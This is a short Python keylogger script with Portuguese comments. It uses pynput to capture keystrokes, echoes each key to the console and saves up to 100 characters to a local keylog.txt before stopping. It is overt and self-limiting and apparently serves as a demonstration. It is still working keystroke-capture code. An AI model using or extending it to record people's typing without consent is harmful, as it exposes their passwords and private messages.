from pynput.keyboard import Key, Listener

# Armazena todas as teclas capturadas
registro_teclas = ""

def ao_pressionar(tecla):
    global registro_teclas

    # Teclas especiais precisam de tratamento diferenciado
    if tecla == Key.space:
        registro_teclas += " "
        print(f"Tecla: [ESPACO] | Contador: {len(registro_teclas)}/100")
    elif tecla == Key.enter:
        registro_teclas += "\n"
        print(f"Tecla: [ENTER] | Contador: {len(registro_teclas)}/100")
    elif tecla == Key.esc:
        if registro_teclas:
            with open("keylog.txt", "w") as arquivo:
                arquivo.write(registro_teclas)
            print(f"ESC pressionado - {len(registro_teclas)} caracteres salvos em keylog.txt")
        else:
            print("ESC pressionado - Nenhum dado para salvar")
        return False
    else:
        # Captura caracteres normais (letras, numeros, simbolos)
        if hasattr(tecla, "char"):
            caractere = tecla.char
            if caractere is not None:
                registro_teclas += caractere
                print(f"Tecla: '{caractere}' | Contador: {len(registro_teclas)}/100")

    # Tamanho limite de 100 caracteres
    if len(registro_teclas) >= 100:
        with open("keylog.txt", "w") as arquivo:
            arquivo.write(registro_teclas)
        print("100 caracteres capturados. Keylogger finalizado.")
        return False


def main():
    # Inicia o listener do teclado
    with Listener(on_press=ao_pressionar) as ouvinte:
        print("Keylogger iniciado. O programa sera finalizado ao atingir 100 caracteres ou ao pressionar ESC.")
        ouvinte.join()


if __name__ == "__main__":
    main()
